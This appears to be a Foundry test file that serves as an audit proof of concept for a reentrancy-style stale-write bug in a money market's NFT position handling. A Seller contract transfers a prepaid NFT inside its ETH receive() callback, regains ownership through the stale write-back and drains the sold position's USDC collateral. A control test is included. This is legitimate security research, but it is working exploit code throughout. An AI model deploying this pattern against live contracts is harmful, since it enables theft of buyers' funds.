// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.21;

import { MoneyMarketTest } from "../foundry/moneyMarket/main.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// GBL-H2: operate() caches _nftConfigs[nftId] (owner in low 160 bits) and hands it to the D3 callback.
/// The D3 withdraw branch pays `to_` (native ETH -> raw call, capped at SafeTransfer.MAX_NATIVE_TRANSFER_GAS = 50k)
/// BEFORE _handleD3PositionDeletion -> _deletePosition (other/helpers.sol:64) writes the cached word back.
/// ERC721.transferFrom (base/erc721.sol:73) has no lock, so an NFT sold inside receive() reverts to the seller.

interface IMM {
    function operate(uint256, uint256, bytes calldata) external payable returns (uint256, uint256);
    function transferFrom(address, address, uint256) external;
    function ownerOf(uint256) external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function getApproved(uint256) external view returns (address);
    function tokenOfOwnerByIndex(address, uint256) external view returns (uint256);
}

/// Seller of an NFT whose price the buyer already paid (OTC / prepaid deal). The seller delivers the NFT
/// inside the ETH callback of a D3 full withdraw (all ETH transfers are capped at 50k gas, so the callback
/// is kept lean; the slots it touches are warmed earlier in the same tx).
contract Seller {
    IMM public immutable mm;
    address public immutable buyer;
    uint256 public nftId;
    bool public sellInReceive;
    uint256 public ethReceived;

    constructor(IMM mm_, address buyer_) { mm = mm_; buyer = buyer_; }

    function setup(uint256 nftId_, bool sellInReceive_) external { nftId = nftId_; sellInReceive = sellInReceive_; }

    function withdrawD3Full(uint256 posIdx_) external {
        uint256 id = nftId;
        if (sellInReceive) {
            // warm the ERC721 slots that transferFrom touches (EIP-2929 warmth lasts for the whole tx)
            mm.balanceOf(buyer);
            mm.balanceOf(address(this));
            mm.getApproved(id);
        }
        uint256 balBefore = address(this).balance;
        mm.operate(id, posIdx_, abi.encode(-int256(1_000_000 * 1e6), -int256(250 ether), uint256(0), uint256(0), address(this)));
        ethReceived = address(this).balance - balBefore;
    }

    function deliver() external { mm.transferFrom(address(this), buyer, nftId); }

    function withdrawSupplyAll(uint256 posIdx_) external {
        mm.operate(nftId, posIdx_, abi.encode(type(int256).min, address(this)));
    }

    receive() external payable {
        if (sellInReceive) mm.transferFrom(address(this), buyer, nftId); // NFT delivered to buyer
    }
}

contract GBL_H2 is MoneyMarketTest {
    address buyer = makeAddr("gblBuyer");
    uint256 constant USDC_INDEX = 2;
    uint256 constant SUPPLY_USDC = 5_000e6;
    uint256 constant PRICE = 4_000e6;

    function _numPositions(uint256 nftId) internal view returns (uint256) {
        return (moneyMarket.readFromStorage(keccak256(abi.encode(nftId, uint256(2)))) >> 204) & 0x3FF;
    }

    /// NFT: pos1 = D3 USDC/ETH LP, pos2 = USDC normal supply; handed to a Seller; buyer pre-pays PRICE.
    function _build(bool sellInReceive) internal returns (uint256 nftId, Seller seller) {
        D3D4TestVars memory vars = _setupD3Pool();
        (nftId, vars.positionIndex) =
            _depositD3Position(vars.dexKey, vars.positionTickLower, vars.positionTickUpper, 2000 * 1e6, 0.5 ether);
        assertEq(vars.positionIndex, 1, "D3 at index 1");
        (, uint256 supplyIdx) = moneyMarket.operate(nftId, 0, abi.encode(1, USDC_INDEX, SUPPLY_USDC));
        assertEq(supplyIdx, 2, "supply at index 2");
        assertEq(_numPositions(nftId), 2);

        IMM mm = IMM(address(moneyMarket));
        seller = new Seller(mm, buyer);
        mm.transferFrom(address(this), address(seller), nftId);
        assertEq(mm.ownerOf(nftId), address(seller));
        seller.setup(nftId, sellInReceive);

        // buyer pays the seller for the NFT up front
        deal(address(USDC), buyer, PRICE);
        vm.prank(buyer);
        IERC20(address(USDC)).transfer(address(seller), PRICE);
    }

    function test_GBL_H2_sellInsideReceive_sellerKeepsNft() public {
        (uint256 nftId, Seller seller) = _build(true);
        IMM mm = IMM(address(moneyMarket));
        assertEq(mm.balanceOf(address(seller)), 1);
        assertEq(mm.balanceOf(buyer), 0);

        seller.withdrawD3Full(1);

        // ETH reached the seller via the raw call (receive() did not revert -> no DexV2 fallback storing)
        emit log_named_uint("ETH received by seller (wei)", seller.ethReceived());
        assertGt(seller.ethReceived(), 0.49 ether, "receive() succeeded and got the ETH");
        assertEq(_numPositions(nftId), 1, "D3 position deleted via _deletePosition");

        // the transfer inside receive() happened: buyer's ERC721 index/balance was updated
        emit log_named_uint("balanceOf(seller)", mm.balanceOf(address(seller)));
        emit log_named_uint("balanceOf(buyer)", mm.balanceOf(buyer));
        assertEq(mm.balanceOf(buyer), 1, "buyer balance 1 (transfer executed)");
        assertEq(mm.tokenOfOwnerByIndex(buyer, 0), nftId, "buyer enumerates the NFT");
        assertEq(mm.balanceOf(address(seller)), 0, "seller balance 0");

        // IMPACT: stale write-back restored the seller as owner
        address ownerAfter = mm.ownerOf(nftId);
        emit log_named_address("ownerOf after tx", ownerAfter);
        assertEq(ownerAfter, address(seller), "ownership reverted to seller");

        // buyer cannot operate the remaining supply position (now index 1) nor transfer the NFT
        vm.prank(buyer);
        vm.expectRevert();
        mm.operate(nftId, 1, abi.encode(type(int256).min, buyer));
        vm.prank(buyer);
        vm.expectRevert();
        mm.transferFrom(buyer, address(0xBEEF), nftId);

        // seller (paid PRICE) drains the remaining collateral of the sold NFT
        uint256 usdcBefore = IERC20(address(USDC)).balanceOf(address(seller));
        seller.withdrawSupplyAll(1);
        uint256 drained = IERC20(address(USDC)).balanceOf(address(seller)) - usdcBefore;
        emit log_named_uint("seller drained remaining USDC supply (6dp)", drained);
        assertApproxEqAbs(drained, SUPPLY_USDC, 1e6, "seller withdrew the sold NFT's collateral");
        assertEq(IERC20(address(USDC)).balanceOf(buyer), 0, "buyer got nothing");

        // further corruption: seller (balance 0) cannot move the NFT on (_remove underflows)
        vm.prank(address(seller));
        (bool ok,) = address(moneyMarket).call(
            abi.encodeWithSelector(IMM.transferFrom.selector, address(seller), address(0xCAFE), nftId)
        );
        emit log_named_uint("seller onward transferFrom succeeded (1=yes)", ok ? 1 : 0);
        assertFalse(ok, "NFT is stuck: owner has balance 0");
    }

    /// Control: the same delivery done outside the ETH callback gives the buyer ownership.
    function test_GBL_H2_control_sellOutsideCallback() public {
        (uint256 nftId, Seller seller) = _build(false);
        IMM mm = IMM(address(moneyMarket));

        seller.withdrawD3Full(1);
        assertGt(seller.ethReceived(), 0.49 ether);
        assertEq(_numPositions(nftId), 1, "D3 position deleted");
        seller.deliver();

        assertEq(mm.ownerOf(nftId), buyer, "buyer owns NFT");
        assertEq(mm.balanceOf(buyer), 1);
        assertEq(mm.balanceOf(address(seller)), 0);

        vm.expectRevert();
        seller.withdrawSupplyAll(1);

        vm.prank(buyer);
        mm.operate(nftId, 1, abi.encode(type(int256).min, buyer));
        assertApproxEqAbs(IERC20(address(USDC)).balanceOf(buyer), SUPPLY_USDC, 1e6, "buyer gets the collateral");
    }
}
